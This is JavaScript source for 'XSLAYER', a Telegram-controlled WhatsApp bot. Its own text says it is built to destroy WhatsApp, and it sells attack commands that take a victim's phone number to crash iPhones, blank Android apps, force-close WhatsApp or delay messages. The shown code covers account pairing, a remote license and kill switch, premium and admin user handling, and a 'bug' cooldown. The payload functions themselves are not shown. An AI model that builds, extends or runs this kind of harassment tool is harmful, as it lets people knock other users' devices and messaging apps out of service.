const {
    default: makeWASocket,
    useMultiFileAuthState,
    downloadContentFromMessage,
    emitGroupParticipantsUpdate,
    emitGroupUpdate,
    generateForwardMessage,
    generateWAMessageContent,
    generateWAMessage,
    makeInMemoryStore,
    prepareWAMessageMedia,
    generateWAMessageFromContent,
    MediaType,
    areJidsSameUser,
    WAMessageStatus,
    downloadAndSaveMediaMessage,
    AuthenticationState,
    GroupMetadata,
    initInMemoryKeyStore,
    getContentType,
    MiscMessageGenerationOptions,
    useSingleFileAuthState,
    BufferJSON,
    WAMessageProto,
    MessageOptions,
    WAFlag,
    WANode,
    WAMetric,
    ChatModification,
    MessageTypeProto,
    WALocationMessage,
    ReConnectMode,
    WAContextInfo,
    proto,
    WAGroupMetadata,
    ProxyAgent,
    waChatKey,
    MimetypeMap,
    MediaPathMap,
    WAContactMessage,
    WAContactsArrayMessage,
    WAGroupInviteMessage,
    WATextMessage,
    WAMessageContent,
    WAMessage,
    BaileysError,
    WA_MESSAGE_STATUS_TYPE,
    MediaConnInfo,
    URL_REGEX,
    WAUrlInfo,
    WA_DEFAULT_EPHEMERAL,
    WAMediaUpload,
    jidDecode,
    mentionedJid,
    processTime,
    Browser,
    MessageType,
    Presence,
    WA_MESSAGE_STUB_TYPES,
    Mimetype,
    relayWAMessage,
    Browsers,
    GroupSettingChange,
    DisConnectReason,
    WASocket,
    getStream,
    WAProto,
    isBaileys,
    AnyMessageContent,
    fetchLatestBaileysVersion,
    templateMessage,
    InteractiveMessage,
    Header,
} = require('@whiskeysockets/baileys');
const fs = require("fs-extra");
const JsConfuser = require("js-confuser");
const P = require("pino");
const crypto = require("crypto");
const dotenv = require("dotenv");
const FormData = require("form-data");
const path = require("path");
const { GoogleGenAI } = require("@google/genai");
const sessions = new Map();
const { exec } = require("child_process")
const https = require("https")
const readline = require('readline');
const cd = "./assets/cooldown.json";
const vm = require('vm');
const axios = require("axios");
const chalk = require("chalk");
const moment = require('moment');
const config = require("./settings/config.js");
const { OpenAI } = require("openai");
const TelegramBot = require("node-telegram-bot-api");
const BOT_TOKEN = config.BOT_TOKEN;
const SESSIONS_DIR = "./sessions";
const SESSIONS_FILE = "./sessions/active_sessions.json";
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const bot = new TelegramBot(BOT_TOKEN, { polling: true });
const blacklist = ["8461214077", "8434073344", "7480469593"]; // tambahin aja jngn hapus

function logError(error, context = "General") {
  const time = new Date().toLocaleString("id-ID")
  let file = "Tidak diketahui"
  let line = "-"
  let column = "-"
  if (error.stack) {
    const match = error.stack.match(/\((.*):(\d+):(\d+)\)/)
    if (match) {
      file = match[1]
      line = match[2]
      column = match[3]
    }
  }
  console.error(`\n❌ [${time}] [${context}]`)
  console.error(`File: ${file}`)
  console.error(`Line: ${line}, Column: ${column}`)
  console.error(`Reason: ${error.message}`)
  console.error("========================================\n")
}

process.on("uncaughtException", (error) => logError(error, "Uncaught Exception"))
process.on("unhandledRejection", (reason) => logError(reason, "Unhandled Rejection"))
bot.on("polling_error", (error) => logError(error, "Polling Error"))
bot.on("webhook_error", (error) => logError(error, "Webhook Error"))

fs.watch(".", (eventType, filename) => {
  if (filename && filename.endsWith(".js")) {
    try {
      require(filename)
    } catch (err) {
      logError(err, `File Error: ${filename}`)
    }
  }
})

function formatMemory() {
  const usedMB = process.memoryUsage().rss / 1024 / 1024;
  return `${usedMB.toFixed(0)} MB`;
}
// ~ Thumbnail Vid
const vidthumbnail = "https://files.catbox.moe/g96dip.mp4";
// ~ Database Url
const databaseURL = "https://raw.githubusercontent.com/BalzyOfficial/db-slayer/refs/heads/main/tokens.json";

let tokensRegistered = false;
async function isTokenRegistered(token) {
    try {
        const response = await axios.get(databaseURL);
        const tokenData = response.data;

        if (!tokenData.tokens.includes(token)) {
            console.log(chalk.red(`
      ⠀⠀⠀⢀⡠⠄⠒⠈⠉⠉⠁⠀⠉⠉⠁⠒⠠⠄⡀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⡠⠂⠁⠀⠀⢀⡀⠤⠄⠀⠀⠠⠤⢄⡀⠀⠀⠈⠑⢤⡀⠀⠀⠀⠀
⠀⠀⠀⡠⠊⠀⠀⢠⡔⠊⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠢⢄⠀⠀⠈⢦⠀⠀⠀
⠀⢀⠌⠀⠀⣀⠀⠀⠙⢆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠱⡀⠀
⠀⠎⠀⠀⡰⠁⠑⢄⠀⠀⠑⢄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢣⠀⠀⠐⡀
⠸⠀⠀⠰⠁⠀⠀⠀⠑⢄⠀⠀⠑⢄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢃⠀⠀⢡
⡇⠀⠀⠇⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠑⢤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠀⠀⠘
⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠙⢄⠀⠀⠀⠀⠀⠀⠀⠀⠀⡆⠀⠀
⡇⠀⠀⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠑⢄⠀⠀⠀⠀⠀⠀⢀⠀⠀⢠
⢱⠀⠀⠱⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠑⢄⠀⠀⠀⠀⡜⠀⠀⡘
⠀⢆⠀⠀⠡⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠑⢦⡀⡜⠀⠀⢠⠁
⠀⠈⢧⡀⠀⠑⢄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠑⢄⠀⠀⠉⠀⠀⡰⠃⠀
⠀⠀⠀⠑⣄⠀⠀⠑⠢⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⠤⠃⠀⠀⢀⠜⠁⠀⠀
⠀⠀⠀⠀⠈⠓⢄⡀⠀⠀⠉⠐⠒⠀⠀⠀⠀⠐⠂⠉⠀⠀⠀⡠⠔⠁⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠈⠐⠢⠄⣀⣀⣀⠀⠀⢀⣀⣀⠠⠄⢂⠁⠀⠀⠀⠀⠀⠀⠀
「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」\n❌ Your Bot Token Is Not Registered\n— Please Contact The Owner\n— @ucuppsuper ( Telegram )`));
            process.exit(1); // Keluar dari script
            tokensRegistered = false;
        } else {
            console.log(chalk.magenta(`
      ⠀⠀⢀⣴⣿⣿⣿⣷⣶⣴⣾⣿⣿⣿⣦⡀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⣀⣤⣤⣴⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣤⣤⣤⡄⠀⠀⠀⠀
⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣷⠀⠀⠀
⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡀⠄⠀
⢀⣤⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣾⣧⣦⡀
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠁⠈⠻⣿⣿⣿⣿⣿⣿⣿
⢿⣿⣿⣿⣿⣿⣿⣿⡿⠻⣿⣿⣿⣿⣿⣿⣿⠟⠁⠀⢀⣴⣽⣾⢿⣿⣿⣿⣿⣿
⢈⣿⣿⣿⣿⣿⣿⣯⡀⠀⠈⠻⣿⣿⣿⠟⠀⠀⢀⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡁
⣾⣿⣿⣿⣿⣿⣿⣿⣿⣦⡀⠀⠈⠛⠁⠀⢀⢐⣿⣿⣿⣾⢿⣿⣿⣿⣿⣿⣿⣷
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⡀⠀⢀⣴⣯⣿⣿⣿⣿⣿⣾⣽⣿⣿⣿⣿⣿⣿
⠈⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠁
⠀⠀⠀⣿⣿⣿⣿⣿⣿⣷⣿⣿⣽⣿⣿⣿⣿⣿⣿⣿⢿⣿⣿⣿⣿⣿⣿⠇⠀⠀
⠀⠀⠀⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣻⣿⣿⣿⣾⣿⣿⣿⣿⣿⡿⠀⠀⠀
⠀⠀⠀⠀⠉⠛⠛⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣯⣿⣿⠟⠛⠛⠉⠁⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠻⣿⣿⣿⠿⢿⡻⠿⣿⣿⣿⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀\n「 ⓘ. XSLAYER 」\n– Version : 6.0\n– Developer : balzy\n– Telegram : @ucuppsuper\n`));
        }
        tokensRegistered = true;
    } catch (error) {
        console.error("❌ Gagal mengambil data token:", error.message);
        process.exit(1);
    }
}


isTokenRegistered(BOT_TOKEN);

const switchUrl = "https://raw.githubusercontent.com/BalzyOfficial/db-slayer/refs/heads/main/tokens.json"; 
async function checkSecurityAndStart() {
    try {
        // --- Cek Status Kill Switch --- \\
        const { data: switchData } = await axios.get(switchUrl, { timeout: 5000 });
        
        if (switchData.status === 'block') {
            const message = switchData.message || 'Lisensi telah dicabut.';
            
            console.error(chalk.red('[ ❌ ] Akses Ditolak : Bot telah dihentikan!'));
            console.error(chalk.white(`From Devoloper : ${message}`));
            process.exit(1); 
        }

        return true; 

    } catch (e) {
        console.error(chalk.yellow('⚠️ Gagal memverifikasi status dari GitHub. Menghentikan bot untuk keamanan.'), e.message);
        
        process.exit(1);
    }
}

function ensureFileExists(filePath, defaultData = []) {
    if (!fs.existsSync(filePath)) {
        fs.writeFileSync(filePath, JSON.stringify(defaultData, null, 2));
    }
}

ensureFileExists('./database/premium.json');
ensureFileExists('./database/admin.json');

let premiumUsers = JSON.parse(fs.readFileSync('./database/premium.json'));
let adminUsers = JSON.parse(fs.readFileSync('./database/admin.json'));

function savePremiumUsers() {
    fs.writeFileSync('./database/premium.json', JSON.stringify(premiumUsers, null, 2));
}

function saveAdminUsers() {
    fs.writeFileSync('./database/admin.json', JSON.stringify(adminUsers, null, 2));
}

function watchFile(filePath, updateCallback) {
    fs.watch(filePath, (eventType) => {
        if (eventType === 'change') {
            try {
                const updatedData = JSON.parse(fs.readFileSync(filePath));
                updateCallback(updatedData);
                console.log(`File ${filePath} updated successfully.`);
            } catch (error) {
                console.error(`Error updating ${filePath}:`, error.message);
            }
        }
    });
}

watchFile('./database/premium.json', (data) => (premiumUsers = data));
watchFile('./database/admin.json', (data) => (adminUsers = data));

const File_User_IDS = 'database/userids.json';

function readUserIds() {
    try {
        const data = fs.readFileSync(File_User_IDS, 'utf8');
        return JSON.parse(data);
    } catch (error) {
        console.error('Gagal membaca daftar ID pengguna:', error);
        return [];
    }
}


function saveUserIds(userIds) {
    try {
        fs.writeFileSync(File_User_IDS, JSON.stringify(Array.from(userIds)), 'utf8');
    } catch (error) {
        console.error('Gagal menyimpan daftar ID pengguna:', error);
    }
}

const userIds = new Set(readUserIds());

function addUser(userId) {
    if (!userIds.has(userId)) {
        userIds.add(userId);
        saveUserIds(userIds);
        console.log(`User ${userId} Has Been Added.`);
    }
}

let sock;

function saveActiveSessions(botNumber) {
  try {
    const sessions = [];
    if (fs.existsSync(SESSIONS_FILE)) {
      const existing = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      if (!existing.includes(botNumber)) {
        sessions.push(...existing, botNumber);
      }
    } else {
      sessions.push(botNumber);
    }
    fs.writeFileSync(SESSIONS_FILE, JSON.stringify(sessions));
  } catch (error) {
    console.error("Error saving session:", error);
  }
}

async function initializeWhatsAppConnections() {
  try {
    if (fs.existsSync(SESSIONS_FILE)) {
      const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      console.log(`Ditemukan ${activeNumbers.length} sesi WhatsApp aktif`);

      for (const botNumber of activeNumbers) {
        console.log(`Mencoba menghubungkan WhatsApp: ${botNumber}`);
        const sessionDir = createSessionDir(botNumber);
        const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

        sock = makeWASocket ({
          auth: state,
          printQRInTerminal: true,
          logger: P({ level: "silent" }),
          defaultQueryTimeoutMs: undefined,
        });

        // Tunggu hingga koneksi terbentuk
        await new Promise((resolve, reject) => {
          sock.ev.on("Connection.update", async (update) => {
            const { Connection, lastDisConnect } = update;
            if (Connection === "open") {
              console.log(`Bot ${botNumber} terhubung!`);
              sessions.set(botNumber, sock);
              resolve();
            } else if (Connection === "close") {
              const shouldReConnect =
                lastDisConnect?.error?.output?.statusCode !==
                DisConnectReason.loggedOut;
              if (shouldReConnect) {
                console.log(`Mencoba menghubungkan ulang bot ${botNumber}...`);
                await initializeWhatsAppConnections();
              } else {
                reject(new Error("Koneksi ditutup"));
              }
            }
          });

          sock.ev.on("creds.update", saveCreds);
        });
      }
    }
  } catch (error) {
    console.error("Error initializing WhatsApp Connections:", error);
  }
}

let isWhatsAppConnected = false;
function createSessionDir(botNumber) {
  const deviceDir = path.join(SESSIONS_DIR, `device${botNumber}`);
  if (!fs.existsSync(deviceDir)) {
    fs.mkdirSync(deviceDir, { recursive: true });
  }
  return deviceDir;
}

async function ConnectToWhatsApp(botNumber, chatId) {
  let statusMessage = await bot
    .sendMessage(
      chatId,
      `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
⚘. - Number : ${botNumber}.
⤷ Status : Process
`,
      { parse_mode: "HTML" }
    )
    .then((msg) => msg.message_id);

  const sessionDir = createSessionDir(botNumber);
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

  sock = makeWASocket ({
    auth: state,
    printQRInTerminal: false,
    logger: P({ level: "silent" }),
    defaultQueryTimeoutMs: undefined,
  });

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === "close") {
    isWhatsAppConnected = false;
      const statusCode = lastDisconnect?.error?.output?.statusCode;
      if (statusCode && statusCode >= 500 && statusCode < 600) {
        await bot.editMessageText(
          `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
⚘. - Number : ${botNumber}.
⤷ Status : Not Connected
`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "HTML",
          }
        );
        await ConnectToWhatsApp(botNumber, chatId);
      } else {
        await bot.editMessageText(
          `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍」</b></blockquote>
⚘. - Number : ${botNumber}.
⤷ Status : Gagal ❌
`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "HTML",
          }
        );
        try {
          fs.rmSync(sessionDir, { recursive: true, force: true });
        } catch (error) {
          console.error("Error deleting session:", error);
        }
      }
    } else if (connection === "open") {
      isWhatsAppConnected = true;
      sessions.set(botNumber, sock);
      saveActiveSessions(botNumber);
      await bot.editMessageText(
        `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
⚘. - Number : ${botNumber}.
⤷ Status : Connected
`,
        {
          chat_id: chatId,
          message_id: statusMessage,
          parse_mode: "HTML",
        }
      );
    } else if (connection === "connecting") {
      await new Promise((resolve) => setTimeout(resolve, 1000));
      try {
        if (!fs.existsSync(`${sessionDir}/creds.json`)) {
  let customcode = "SLYRCORE"
  const code = await sock.requestPairingCode(botNumber, customcode);
  const formattedCode = code.match(/.{1,4}/g)?.join("-") || code;

  await bot.editMessageText(
    `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
⚘. - Number : ${botNumber}.
⤷ Code Pairing : ${formattedCode}
`,
    {
      chat_id: chatId,
      message_id: statusMessage,
      parse_mode: "HTML",
  });
};
      } catch (error) {
        console.error("Error requesting pairing code:", error);
        isWhatsAppConnected = false;
        await bot.editMessageText(
          `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍」</b></blockquote>
⚘. - Number : ${botNumber}.
⤷ Status : Error ❌ ${error.message}
`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "HTML",
          }
        );
      }
    }
  });

  sock.ev.on("creds.update", saveCreds);

  return sock;
}

// ~ Fungsional Function Before Parameters
function formatRuntime(seconds) {
  const days = Math.floor(seconds / (3600 * 24));
  const hours = Math.floor((seconds % (3600 * 24)) / 3600);
  const minutes = Math.floor((seconds % 3600) / 60);
  const secs = seconds % 60;
  
  return `${days} Days ⤥ ${hours} Hours ⤥ ${minutes} Minutes ⤥ ${secs} Seconds`;
}

const startTime = Math.floor(Date.now() / 1000); 

function getBotRuntime() {
  const now = Math.floor(Date.now() / 1000);
  return formatRuntime(now - startTime);
}

//~ Get Speed Bots
function getSpeed() {
  const startTime = process.hrtime();
  return getBotSpeed(startTime); 
}

//~ Date Now
function getCurrentDate() {
  const now = new Date();
  const options = { weekday: "long", year: "numeric", month: "long", day: "numeric" };
  return now.toLocaleDateString("id-ID", options); 
}

// ~ Cooldown
const loadCooldown = () => {
    try {
        const data = fs.readFileSync(cd)
        return JSON.parse(data).cooldown || 5
    } catch {
        return 5
    }
}

let cooldownData = fs.existsSync(cd) ? JSON.parse(fs.readFileSync(cd)) : { time: 5 * 60 * 1000, users: {} };

function saveCooldown() {
    fs.writeFileSync(cd, JSON.stringify(cooldownData, null, 2));
}

function checkCooldown(userId) {
    if (cooldownData.users[userId]) {
        const remainingTime = cooldownData.time - (Date.now() - cooldownData.users[userId]);
        if (remainingTime > 0) {
            return Math.ceil(remainingTime / 1000); 
        }
    }
    cooldownData.users[userId] = Date.now();
    saveCooldown();
    setTimeout(() => {
        delete cooldownData.users[userId];
        saveCooldown();
    }, cooldownData.time);
    return 0;
}

function setCooldown(timeString) {
    const match = timeString.match(/(\d+)([smh])/);
    if (!match) return "Format salah! Gunakan contoh: /setcd 5m";

    let [_, value, unit] = match;
    value = parseInt(value);

    if (unit === "s") cooldownData.time = value * 1000;
    else if (unit === "m") cooldownData.time = value * 60 * 1000;
    else if (unit === "h") cooldownData.time = value * 60 * 60 * 1000;

    saveCooldown();
    return ` Cooldown has been set to ${value}${unit}`;
}

function getPremiumStatus(userId) {
  const user = premiumUsers.find(user => user.id === userId);
  if (user && new Date(user.expiresAt) > new Date()) {
    return `Premium ! - ${new Date(user.expiresAt).toLocaleString("id-ID")}`;
  } else {
    return "Tidak - Tidak ada waktu aktif";
  }
}
 
function isOwner(userId) {
  return config.OWNER_ID.includes(userId.toString());
}

let users = [];
if (fs.existsSync("users.json")) {
  try {
    users = JSON.parse(fs.readFileSync("users.json"));
  } catch (err) {
    console.error("Gagal membaca users.json:", err);
    users = [];
  }
} else {
  fs.writeFileSync("users.json", JSON.stringify([]));
}

const bugRequests = {};

let tokenValidated = false;
let secureMode = false;

bot.on("message", async (msg) => {
  if (secureMode) return;
  
  const chatId = msg.chat.id;
  if (!users.includes(chatId)) {
    users.push(chatId);
    fs.writeFileSync("users.json", JSON.stringify(users, null, 2));
  }
  
  const text = msg.text ? msg.text.trim() : "";

  if (!tokenValidated && !text.startsWith("/start")) {
    return bot.sendMessage(
      chatId,
      "🔒 Akses terkunci.\nKetik: `/start <token>` untuk mengaktifkan bot.",
      { parse_mode: "Markdown" }
    );
  }
});

bot.onText(/^\/start(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const args = match[1] ? match[1].trim().split(/\s+/) : [];
  const isAllowed = await checkSecurityAndStart();
    
  if (isAllowed) {
    }
  if (!tokensRegistered) {
    return bot.sendMessage(msg.chat.id, "❌ Token Anda Tidak Terdaftar !!");
    process.exit(1);
  }
  if (!users.includes(chatId)) {
    users.push(chatId);
    fs.writeFileSync("users.json", JSON.stringify(users, null, 2));
  }
   if (blacklist.includes(chatId)) {
        return bot.sendMessage(msg.chat.id, "❌ Anda Telah Masuk Dalam List Blacklist.");
    }
   
  if (!tokenValidated) {
  // Harus ada dua argumen: password dan token
  if (args.length < 1) {
    return bot.sendMessage(
      chatId,
      "🔑 Masukkan token Anda.\nFormat:\n`/start <token>`",
      { parse_mode: "Markdown" }
    );
  }

  const [userToken] = args;

  try {
    const resToken = await axios.get(databaseURL);
    const tokens = (resToken.data && resToken.data.tokens) || [];

    // Validasi token
    if (!tokens.includes(userToken) || userToken !== BOT_TOKEN) {
      return bot.sendMessage(chatId, "❌ Token tidak terdaftar, masukkan yang valid.");
    }

    tokenValidated = true;
    return bot.sendMessage(
      chatId,
      "🌺 Tokens Valid, Please Using Command /menu"
    );
  } catch (err) {
    console.error("Verifikasi gagal:", err);
    return bot.sendMessage(chatId, "❌ Gagal memverifikasi token.");
   }
   } else {
    bot.sendMessage(chatId, "✅ Bot Active Please Using Command /menu.");
  }
});

bot.onText(/^\/menu(?:\s+(.+))?/, async (msg, match) => {
  const isAllowed = await checkSecurityAndStart();
  
   if (isAllowed) {
    }
   if (!tokensRegistered) {
    return bot.sendMessage(msg.chat.id, "❌ Token Anda Tidak Terdaftar !!");
    process.exit(1);
  }
   if (blacklist.includes(msg.chat.id)) {
        return bot.sendMessage(msg.chat.id, "❌ Anda Telah Masuk Dalam List Blacklist.");
    }
    if (!users.includes(msg.chat.id)) {
    users.push(chatId);
    fs.writeFileSync("users.json", JSON.stringify(users, null, 2));
  }
  if (!tokenValidated) {
    return bot.sendMessage(msg.chat.id, "🔑 Masukkan password dan token Anda.\nFormat:\n`/start <token>`");
  }
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const username = msg.from.username ? `@${msg.from.username}` : "Tidak ada username";
  const premiumStatus = getPremiumStatus(senderId);
  const runtime = getBotRuntime();
  const memory = formatMemory();
  const senderStatus = isWhatsAppConnected ? "⤥ Connected" : "⤥ Disconnect";
  const cooldown = checkCooldown(senderId);

  bot.sendVideo(chatId, vidthumbnail, {
caption: `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
─ 私は WhatsApp を破壊することを目的とした <b>𝙓𝙎𝙇𝘼𝙔𝙀𝙍 </b>スクリプトボットです。よく使用してください。

[ 🦋 ]「 𝗦𝗰𝗿𝗶𝗽𝘁 ⵢ 𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 ꑭ 」
<b>ﾒ. - Script Name : 𝙓𝙎𝙇𝘼𝙔𝙀𝙍</b>
<b>ﾒ. - Version :  6.0 </b>
<b>ﾒ. - Author : @ucuppsuper</b>
<b>ﾒ. - Prefix : / ⤥ [ Slash ]</b>

[ 🍁 ]「 𝗦𝘁𝗮𝘁𝘂𝘀 ⵢ 𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 ꑭ 」
<b>ﾒ. - Status Sender : ${senderStatus}</b>
<b>ﾒ. - Memory : ${memory}</b>
<b>ﾒ. - Runtime : ${runtime}</b>
<b>ﾒ. - Cooldown : ${cooldown} Seconds</b>

<b>[' ©  𝙓𝙎𝙇𝘼𝙔𝙀𝙍 ¿? ']</b>
`,

    parse_mode: "HTML",
    reply_markup: {
     inline_keyboard: [
     [
      { text: "[ ˋཀ ] Slayer - Attack", callback_data: "trashmenu", style: 'Danger' },  
    ],
    [
      { text: "[ ˋཀ ] Slayer - Acces", callback_data: "accesmenu", style: 'primary' },
      { text: "[ ˋཀ ] Slayer - Tools", callback_data: "toolsmenu", style: 'primary' }
    ],
    [
      { text: "[ ˋཀ ] Slayer - Thanks", callback_data: "thanks", style: 'Success' },
      { text: "[ ˋཀ ] Slayer - Main", callback_data: "mainmenu", style: 'Success' }
    ],
    [
      { text: "Author - [ ˋཀ ]", url: "https://t.me/ucuppsuper", style: 'Danger' }
    ]
  ]
 }
 });
    const audioPath = path.join(__dirname, "./assets/balzy.mp3");
  await bot.sendAudio(chatId, audioPath, {
    caption: `𝙓𝙎𝙇𝘼𝙔𝙀𝙍`,
    perfomer: `𝙓𝙎𝙇𝘼𝙔𝙀𝙍`,
  });
});


bot.on("callback_query", async (query) => {
  try {
    const chatId = query.message.chat.id;
    const messageId = query.message.message_id;
    const username = query.from.username ? `@${query.from.username}` : "Tidak ada username";
    const senderId = query.from.id;
    const runtime = getBotRuntime();
    const memory = formatMemory();
    const senderStatus = isWhatsAppConnected ? "⤥ Connected" : "⤥ Disconnect";
    const cooldown = checkCooldown(senderId);
    const premiumStatus = getPremiumStatus(query.from.id);

    let caption = "";
    let replyMarkup = {};

    if (query.data === "trashmenu") {
      caption = `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
─ 私は WhatsApp を破壊することを目的とした <b>𝙓𝙎𝙇𝘼𝙔𝙀𝙍 </b>スクリプトボットです。よく使用してください。

[[ 🦋 ]「 𝗦𝗰𝗿𝗶𝗽𝘁 ⵢ 𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 ꑭ 」
<b>ﾒ. - Script Name : 𝙓𝙎𝙇𝘼𝙔𝙀𝙍</b>
<b>ﾒ. - Version :  6.0 </b>
<b>ﾒ. - Author : @ucuppsuper</b>
<b>ﾒ. - Prefix : / ⤥ [ Slash ]</b>
<b>ﾒ. - Runtime : ${runtime}</b>

<blockquote><b>ⓘ. (' ♰ 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 - Trash ')</b></blockquote>
⚘. - /Goblin - Number
⤷ #- Delay Visible !
⚘. - /Phoenix - Number
⤷ #- Blank Android !
⚘. - /Iosvalince - Number
⤷ #- Crash IPhone !
⚘. - /Forcenix - Number
⤷ #- Forclose New !
`;
      replyMarkup = { inline_keyboard: [[{ text: "Back - Menu !", callback_data: "back_to_main", style: 'Danger' }]] };
    }
    
    if (query.data === "accesmenu") {
      caption = `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
─ 私は WhatsApp を破壊することを目的とした <b>𝙓𝙎𝙇𝘼𝙔𝙀𝙍 </b>スクリプトボットです。よく使用してください。

[ 🦋 ]「 𝗦𝗰𝗿𝗶𝗽𝘁 ⵢ 𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 ꑭ 」
<b>ﾒ. - Script Name : 𝙓𝙎𝙇𝘼𝙔𝙀𝙍</b>
<b>ﾒ. - Version :  6.0 </b>
<b>ﾒ. - Author : @ucuppsuper</b>
<b>ﾒ. - Prefix : / ⤥ [ Slash ]</b>
<b>ﾒ. - Runtime : ${runtime}</b>

<blockquote><b>ⓘ. (' ♰ 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 - Acces ')</b></blockquote>
⚘. - /setcd - Duration
⤷ #- Control Coldown Bugs !
⚘. - /addadmin - ID 
⤷ #- Add Admin Users !
⚘. - /addprem - ID
⤷ #- Add Premium Users 
⚘. - /deladmin - ID
⤷ #- Delete Admin Users !
⚘. - /delprem - ID
⤷ #- Delete Premium Users !
⚘. - /connect - Number
⤷ #- Connect To Whatsapp !
`;
      replyMarkup = { inline_keyboard: [[{ text: "Back - Menu !", callback_data: "back_to_main", style: 'Danger' }]] };
    }
    
    if (query.data === "thanks") {
      caption = `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
─ 私は WhatsApp を破壊することを目的とした <b>𝙓𝙎𝙇𝘼𝙔𝙀𝙍 </b>スクリプトボットです。よく使用してください。

[ 🦋 ]「 𝗦𝗰𝗿𝗶𝗽𝘁 ⵢ 𝗜𝗻𝗳𝗼𝗿𝗺𝗮𝘁𝗶𝗼𝗻 ꑭ 」
<b>ﾒ. - Script Name : 𝙓𝙎𝙇𝘼𝙔𝙀𝙍</b>
<b>ﾒ. - Version :  6.0 </b>
<b>ﾒ. - Author : @ucuppsuper</b>
<b>ﾒ. - Prefix : / ⤥ [ Slash ]</b>
<b>ﾒ. - Runtime : ${runtime}</b>

[ 🕊 ] 「 𝗧𝗵𝗮𝗻𝗸𝘀 ⵢ 𝗧𝗼 ꑭ 」
ﾒ. ucuppsuper.t.me [ Dev 1 ]
ﾒ. WIBZZXfluxx.t.me [ Friend ]
ﾒ. ZyuuOffc.t.me [ Friend ] 
ﾒ. WidixFlow.t.me [ base ]
ﾒ.
ﾒ.
ﾒ.
`;
      replyMarkup = { inline_keyboard: [[{ text: "Back - Menu !", callback_data: "back_to_main", style: 'Danger' }]] };
    }
    
    if (query.data === "mainmenu") {
      caption = `
<blockquote><b>「 ⓘ. 𝙓𝙎𝙇𝘼𝙔𝙀𝙍 」</b></blockquote>
─ 私は WhatsApp を破壊することを目的とした <b>𝙓𝙎𝙇𝘼𝙔𝙀𝙍 </b>スクリプトボットです。よく使用してください。

